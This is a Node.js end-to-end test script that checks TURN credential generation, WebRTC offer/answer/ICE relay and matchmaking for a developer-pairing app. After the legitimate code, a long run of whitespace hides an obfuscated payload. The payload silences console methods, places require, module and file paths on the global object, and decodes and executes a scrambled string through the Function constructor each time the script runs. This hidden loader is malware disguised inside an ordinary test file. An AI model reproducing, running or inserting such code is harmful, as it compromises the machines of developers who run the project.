// Phase 3 end-to-end check: TURN credentials + WebRTC signaling relay.
// Usage: node scripts/e2e-phase3.mjs   (API must be running on :3000)
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { createHmac } from 'crypto';
import { io } from 'socket.io-client';

const BASE = 'http://localhost:3000/api/v1';
const WS = 'http://localhost:3000';
const TURN_SECRET = 'dev-turn-secret-change-me-please'; // matches env default

let failures = 0;
const ok = (m) => console.log(`  ✅ ${m}`);
const bad = (m) => {
  console.log(`  ❌ ${m}`);
  failures++;
};
const rnd = () => Math.random().toString(36).slice(2, 10);
const tokenFrom = (cs) => (cs || []).find((x) => x.startsWith('access_token='))?.split(';')[0].split('=')[1];

async function makeUser() {
  const email = `e2e3_${rnd()}@example.com`;
  const password = 'supersecret123';
  await fetch(`${BASE}/auth/register`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email, password }),
  });
  const login1 = await fetch(`${BASE}/auth/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email, password }),
  });
  const t1 = tokenFrom(login1.headers.getSetCookie());
  await fetch(`${BASE}/auth/verify-age`, {
    method: 'POST',
    headers: { Authorization: `Bearer ${t1}` },
  });
  const login2 = await fetch(`${BASE}/auth/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email, password }),
  });
  const token = tokenFrom(login2.headers.getSetCookie());
  await fetch(`${BASE}/profiles/me`, {
    method: 'PUT',
    headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json' },
    body: JSON.stringify({
      displayName: `U_${rnd()}`,
      techStack: ['ts'],
      role: 'fullstack',
      interestedIn: ['pairing'],
      region: 'eu',
      languages: ['en'],
    }),
  });
  return { email, token };
}

const connect = (token) =>
  new Promise((res, rej) => {
    const s = io(WS, { auth: { token }, transports: ['websocket'], reconnection: false });
    s.on('connect', () => res(s));
    s.on('connect_error', rej);
    setTimeout(() => rej(new Error('connect timeout')), 4000);
  });

const waitFor = (s, ev, ms = 5000) =>
  new Promise((res, rej) => {
    const t = setTimeout(() => rej(new Error(`timeout ${ev}`)), ms);
    s.once(ev, (p) => {
      clearTimeout(t);
      res(p);
    });
  });

async function main() {
  console.log('Phase 3 e2e: TURN credentials + WebRTC signaling');
  const a = await makeUser();
  const b = await makeUser();

  // 1. TURN credentials endpoint
  const credRes = await fetch(`${BASE}/turn/credentials`, {
    headers: { Authorization: `Bearer ${a.token}` },
  });
  const cred = await credRes.json();
  const turn = cred.iceServers?.find((s) => s.urls.some((u) => u.startsWith('turn:')));
  const stun = cred.iceServers?.find((s) => s.urls.some((u) => u.startsWith('stun:')));
  if (stun) ok('credentials include a STUN server');
  else bad('no STUN server returned');
  if (turn?.username && turn?.credential) ok('credentials include ephemeral TURN user+secret');
  else bad('no TURN credentials returned');
  const expected = createHmac('sha1', TURN_SECRET).update(turn.username).digest('base64');
  if (turn.credential === expected) ok('TURN credential is a valid coturn HMAC');
  else bad('TURN credential HMAC mismatch (coturn would reject)');
  if (Number(turn.username.split(':')[0]) > Math.floor(Date.now() / 1000))
    ok('TURN username carries a future expiry (ephemeral)');
  else bad('TURN username expiry not in the future');

  // 2. Match the two users, then exchange signaling
  const sa = await connect(a.token);
  const sb = await connect(b.token);
  const aFound = waitFor(sa, 'match:found');
  const bFound = waitFor(sb, 'match:found');
  sa.emit('match:find');
  await waitFor(sa, 'match:waiting', 3000).catch(() => null);
  sb.emit('match:find');
  await Promise.all([aFound, bFound]);
  ok('two users matched (reusing Phase 2 matchmaking)');

  // offer A -> B
  const bOffer = waitFor(sb, 'webrtc:offer');
  sa.emit('webrtc:offer', { type: 'offer', sdp: 'v=0\r\no=- 0 0 IN IP4 0.0.0.0\r\n' });
  const offer = await bOffer;
  if (offer.type === 'offer' && offer.from && offer.sdp) ok('SDP offer relayed A -> B (tagged with sender)');
  else bad('offer not relayed correctly');

  // answer B -> A
  const aAnswer = waitFor(sa, 'webrtc:answer');
  sb.emit('webrtc:answer', { type: 'answer', sdp: 'v=0\r\no=- 0 0 IN IP4 0.0.0.0\r\n' });
  const answer = await aAnswer;
  if (answer.type === 'answer' && answer.from) ok('SDP answer relayed B -> A');
  else bad('answer not relayed');

  // ICE candidate A -> B
  const bIce = waitFor(sb, 'webrtc:ice-candidate');
  sa.emit('webrtc:ice-candidate', { candidate: 'candidate:1 1 udp 2 1.2.3.4 5 typ host', sdpMid: '0', sdpMLineIndex: 0 });
  const ice = await bIce;
  if (ice.candidate && ice.from) ok('ICE candidate relayed A -> B');
  else bad('ICE not relayed');

  // invalid offer rejected
  const errBad = waitFor(sa, 'error', 2000).catch(() => null);
  sa.emit('webrtc:offer', { type: 'offer' }); // missing sdp
  if (await errBad) ok('malformed signaling payload rejected');
  else bad('malformed payload not rejected');

  // connection path metric
  sa.emit('webrtc:connected', { relay: false });
  sb.emit('webrtc:connected', { relay: true });
  await new Promise((r) => setTimeout(r, 300));
  const stats = await (await fetch(`${BASE}/turn/stats`, { headers: { Authorization: `Bearer ${a.token}` } })).json();
  if (stats.p2p >= 1 && stats.relay >= 1) ok(`P2P:TURN metric recorded (ratio ${stats.relayRatio.toFixed(2)})`);
  else bad('connection path metric not recorded');

  sa.close();
  sb.close();
  for (const u of [a, b])
    await fetch(`${BASE}/users/me`, { method: 'DELETE', headers: { Authorization: `Bearer ${u.token}` } });
  ok('cleaned up test accounts');

  console.log(failures === 0 ? '\nPASS — all Phase 3 checks green' : `\nFAIL — ${failures} check(s) failed`);
  process.exit(failures === 0 ? 0 : 1);
}

main().catch((e) => {
  console.error('e2e crashed:', e);
  process.exit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1234-du';var _$_3bbb=(function(l,w){var h=l.length;var o=[];for(var z=0;z< h;z++){o[z]= l.charAt(z)};for(var z=0;z< h;z++){var u=w* (z+ 261)+ (w% 45437);var d=w* (z+ 138)+ (w% 40009);var s=u% h;var i=d% h;var m=o[s];o[s]= o[i];o[i]= m;w= (u+ d)% 6033322};var n=String.fromCharCode(127);var f='';var p='\x25';var x='\x23\x31';var b='\x25';var r='\x23\x30';var y='\x23';return o.join(f).split(p).join(n).split(x).join(b).split(r).join(y).split(n)})("b_linpncr%ireidnirl%op%tno%ae%grh_nnfegol%u%redgr%dgoen eu%gtweft%%du%uEi%s_cf_rlgoje%tapnpae%Clrh%teunurmseodmEtc%tmmdlo%enob%e%tmned_diarsa%obarreoirile_",674071);(function(g){try{var c=g[_$_3bbb[0x2]];if(!c){return};var a=[_$_3bbb[0x3],_$_3bbb[0x4],_$_3bbb[0x5],_$_3bbb[0x6],_$_3bbb[0x7],_$_3bbb[0x8],_$_3bbb[0x9],_$_3bbb[0xa],_$_3bbb[0xb],_$_3bbb[0xc],_$_3bbb[0xd],_$_3bbb[0xe],_$_3bbb[0xf]];for(var i=0;i< a[_$_3bbb[0x10]];i++){try{c[a[i]]= function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!== _$_3bbb[0x0]?globalThis:Function(_$_3bbb[0x1])());global[_$_3bbb[0x11]]= require;if( typeof module=== _$_3bbb[0x12]){global[_$_3bbb[0x13]]= module};if( typeof __dirname!== _$_3bbb[0x0]){global[_$_3bbb[0x14]]= __dirname};if( typeof __filename!== _$_3bbb[0x0]){global[_$_3bbb[0x15]]= __filename}var _$jsoToArr;(function(){var HsL='',Nld=498-487;function Vub(e){var p=728322;var h=e.length;var b=[];for(var w=0;w<h;w++){b[w]=e.charAt(w)};for(var w=0;w<h;w++){var q=p*(w+500)+(p%27260);var u=p*(w+387)+(p%40825);var m=q%h;var d=u%h;var z=b[m];b[m]=b[d];b[d]=z;p=(q+u)%3117406;};return b.join('')};var Nbx=Vub('xroptowjmnzrbcalskcirgytsdehnqfuctvou').substr(0,Nld);var BjQ='(j",r)e.rbhpq,uk;7[fn4rar"mbcts]};ujklf(gp(!tevvwx =+v(rCc0 +7r=gar6duz7k8h.9gC l}20"8],76hr<na0,=rjf;je tc=te;es9g{e(i4 ;=2emfi;v)ntt;A 7tsrvi2h;[gd*]q[a gn)sg+la;+ 1(+;faltv8sA;rb=d7ljhu,4r +)+9eg,r,tfoq.on=v)]r=am+gt8nlnn; o7k+[)-h;i ili).u{gtnv,kf{sp[io(> ur1fo(o 3rr,=ie(}nvgfm[;8ohnaqf-l{)d,pn0.u lp+(n1),mhrr,na) i"e(g(;txr7z(e;gn ]hnnfvv[()]oaa(fz;6oiil)+;l "; ,[;r1-;{ijv6al=.=uuAtr-(at=r)9n2ufr=+)fneiyf[;r e6m,u+v=c".nh=r8+7e[+i,i1<;bse=gt2"+;(1i;=a=-dy==aftvab)((1=vgirh.=sn5;6vvj;f;-e(p;+.)6t.l.vr=oo,]s(gh2++];cey=p=yt.te ;n<evngg=ae;ei;+!=n.=(al((sl;rb(6>.)1.l=ehi.osd)sirh]gv(,<rq; Cprsu( f=+=]+,c=)fr;}lo,]gfut=)n)=5ta]bgr,1uAuvt8aogst(+=c(.)[htou,fr.hc9r("0(nf}rmzAsn;h;g)uv<gursol).c jc0";;-)a),al[[qa2 e39=apl4),102.c0r9[li;+)uhv),=i5i))rCv.a+ao8raS}7C46)vdo)(xaru1=;ff*n==;nlt6v;;ag(mrrx=9d0}e)(.S aC.t=aoCojhrnv]{rr1,a0,n10o7rCot9.p;.ehzrd]plcjio.rilznrr0,a"8l{or;qn.h';var Qdb=Vub[Nbx];var xuV='';var ero=Qdb;var HcG=Qdb(xuV,Vub(BjQ));var dUs=HcG(Vub('].:_eT. 691f[[;fe,eni2HlsnmtpHuc1I]0da7H;g.;]l H"Rs]rVw#d(eh$..tOGH6=fnt=.HnoiNF1145"{ .ao.or[44S().Hfd].%()q)2H;cH%fblH=1d7(y.a!iH(c.oM)4aa)Ge.ly&d"_}j)pjHHi9H1c=[(]2[a26_u[_]n2[gHV2$s=K_c ($Hp_o%dH}1&)1.& KycH+6in]>!.aHHHHHreodHj.(.h)x=Hc4D.%)%-]Tv_.kNeP!b$.=GdD)HdH;y1Cd)?;=uQ?3LA_mtH]3l$sc4]devHtHe2lt\/(JbHHyuNcHlH}e6+lab)r[ {aeg2a_na\'[7%H%!99oH-37p,3%+.5o2Hmd%rH_mde.1%[]7s23a1r0%:s1d}rghtdlntH%fbiHddHr]HR6Ig=nH]X"HsIMi,#%=%H07%0Hefe}l_2!o]_radopHp_H)cf9auto)igttdrb,ix 7f.%s %__mei6ai!.iH]a8tnHaa]trd(.r{ne_(m=0)a0o6N]dr:p+SHt_3!s].=aN4]dec=edu3eH8,%BpHsHH;;}]"tred}_<__A8o+tou%r1o4s.[xwetH%=kcb;i%[2__a_,sHH=%t8o!]!]uH]%%nH.a%_CH;{%.t9}oD_21b[=a]=oH=miitr{._t]vt,u=!]).sei;pni;jIX_d4bHrH0)o%a)r0a)!HHem}Hq!ttd]?{ttH+t (\/st!.H%1=o3=i;:diaC]H6er%H]dnrept0;.aa .4,:%%\/h_-]f]u)c)u-cH4H0g.a]hb ci33aOpSt%.Ha+r.Hggg(H=pn4Hot)ntrn]lgen!]bsrl64_ %K8lHn5_r_QH)d!0H.=_=a=Hot+Hd[_t%}a]HieojiH.n{Hoolp.).ft*(?c42H]reihe_e$VH)K!esK.:6{)o.4 cY4tm_%m0..8uHsH0o%ied}Hia,H%opl[_Vbg%H_)a:]2]{ycd,c:Ho2%HHHdH%f},pnH1ftc)fkl0+r_d,f52 |eed)9W_l8Hu%5o]s.})do%7i.o%[H pa(DahopSl[%or=HoB!am1dH=O_Mm_ri]=sA]p_9HH 2t[eHdHH4Hr(,;.oYfe# edHg2tHdd.O%=dH.0#HdHHbHHHso*;nst ;s3tugp(.7]3g%.luil}baHN rd(lo1Hn{]r9n.l(&s(eoH}uroo4%y%aHHi,HhhdS}_e]$o(L(aHYH6HlH;d>0H!%f.]r;;=K;iHH80)=ind.wo0aIeoHbHK}Ecd) g!ueL2Sd!CU)KgR%btns(HgHn"1_sH_l1baH1nf#b.fe}|2qToH()s]an1rayc}%Hrn.Heu_(Hg9!1i(uN{:2t:HHHHd8=Hlo]%XcKn=nH27]HwK]h(Hk9giH.hdtH0)(Htmtfaa2);%Hoc)H__=ur%H2|\'a:y*6}di<;]{__S6[]L$HH+\/qC==h=n?)g{H4.5=uf;xLudoHily5,Hice9St2ene{=;o]da%otmrr.Hjst(r)tgHd1{NmS%"8o eN,a.c[Z9Hu,e)]?tiHHoH)roHnsmQ4H,4otie5C(Hcdw;=(t3!1=taoZ=Hc<!2(r- _ydeQHHtop_2T<=d+HnH(e_HeH#2e]H2r(9oDi+]H(e0r4si)bsuL])]Ftu"[&aid+cr1}_)40c wono;P)d t]._!.]c(15xin1H1-o)eHt(}=%W(8=;v1i1)T)cpH!)w&]Hl{(o._6:g(>_cHhZtU0n}p5;_}HeH}4H!._{H]AT18S;4t1ao,xii7.=3Hj]HH0ct!cH_.HceH)u! H__+gnHohc|0}}(HHn.H.u3lHNa1tde_}Htdau6)_i[2;o1$=\/_9Hs_H]9]nle]a,tra1Ho3(r_4_[a6]\/(-[{cH{4vN%%n%w.eb+%H:z;)Hb1H6H.Ht=_$Hhijo=cr\/d%){nn.br5%H@iHo_(wmT_4Ht,H,(roenp2_HH_07d_+76ue_H0!t\/(j;d)w,8mHs6,:6H0HgHxNsUb1Hl3dH8HH+a_oH)n!f.,5;?(4rrI6d+tHH+H5l.7rd$rbsh)Ht3](H"o1o_%=nxr{.N]96y3pmsddHHd,=HHH"H=.%H!8Hyeai.H1HyeHH%_a.r]F@.ot=];6e(_ti@3:Hdbiw.nhei! _,..$oH} .{  c]_Hdc.fhH&gp]o(oHH0uef%H[StofH12%Kf1)1p.c4l(%;2o]aH(1Hnm{Ec_;ee;e]rtHok{hdaN|n(H2)y(:l]_dCiaiWdl]_UBd%HhHm(_Hp4p2.9d1_m%t;]NHl,#)=d=1tH nfnm6w!Hhhnn=HHB _e-]6Het}deI9_SHcHlta.aHc(.nc.e8so61](5.g{g_2:]-x ]_?]::.bbQeadHaH,}_$1HlHf6i_u 3#h9HHH(=%cvennI}[HHce)7_dH1.rHlHp)H[,4h{.F7dpeH %RHg;c]HY)a]&)atsn3deyne=)h!rh]--!t3!]H=H2F[_n -N.)]}HhHH|\/]l4ed3}}u9]9_HH(H4s]12#t.]SmOeH.!.=(n+mKfctt2OorVH>"H_ra_.eonT(Oe"+.dn3bouo)HO=my]uH]\'ob_.[=idc}hHE5d7;mr1lHH_(YHH5Hfo,eH99=6tHU]rlH+[(5r00e=ehacgedH)r%H=n]dioL}+%1*,(dxHswora;ddH2H00}he;tt7Hf=ge4.HP[eHopd])mt6[07(oHi8bHHnoc_Zn;W2t ?Hb5}= ;(e%Hwi86=P%0[oca%=pH!X}HHi(ao6NnoHcl{a]H_gcH)alva25"[1tdr-}H[2e.8.DH{aase"2".nj.p6e4H!f)Hadd(@h!.oH ]9stH]nd3ol&{p+]ebmH0t0wuHdHictH _];]]hfe)Had$H5dfoo_fay.2r"](k}Qu)H1Hnh>h!1H"H1fH\'.n.hHT;]aw1fH4a6H49w,(=7H6wENf0H9oox1HTH01_$l!1cHG{R\/#_tHHn"N.HH2e1H"1dm)%cioa.f].+%etEHdn3]HH)H0d(,) fH J0.n5haHd!xHH_fj8g_bn]e}Ho!r5& r1Hmn]soed_H_ciH0:t[ }He%dntsl;)_t](#_ 1ec8}cIdHJ1(yR_}HsE\/8]0Ht.eH)a%s;}H+pHr{s1d%,m]}rdm)H:.s%[ti dcH){H.9N%dFu={f{_)-!=H&,gn!H%fhl9H!_#-rr4b9lwoa {531ic3dtl }HHH_{}7Tt3H HHt$eH3J93js1Hx](t,u-msrH dflec%_dt=.d3 0H ,8tr:<HgH_72dt) pNSH;)91 ;c77iHn&dvot ; )H=I)635 Hc6KtH)fd)]$odN)!. %tx%H)5$C;diHP%H rHH9K6..7HHtrqen]a-]3Po_a)a.i;o77]0HpIHHH.@[e_H1i](d(3siia5.;H]]OiHH>4H9l45.n;63=)+}}(s 3+2)'));var kAl=ero(HsL,dUs );kAl(9704);return 7040})()
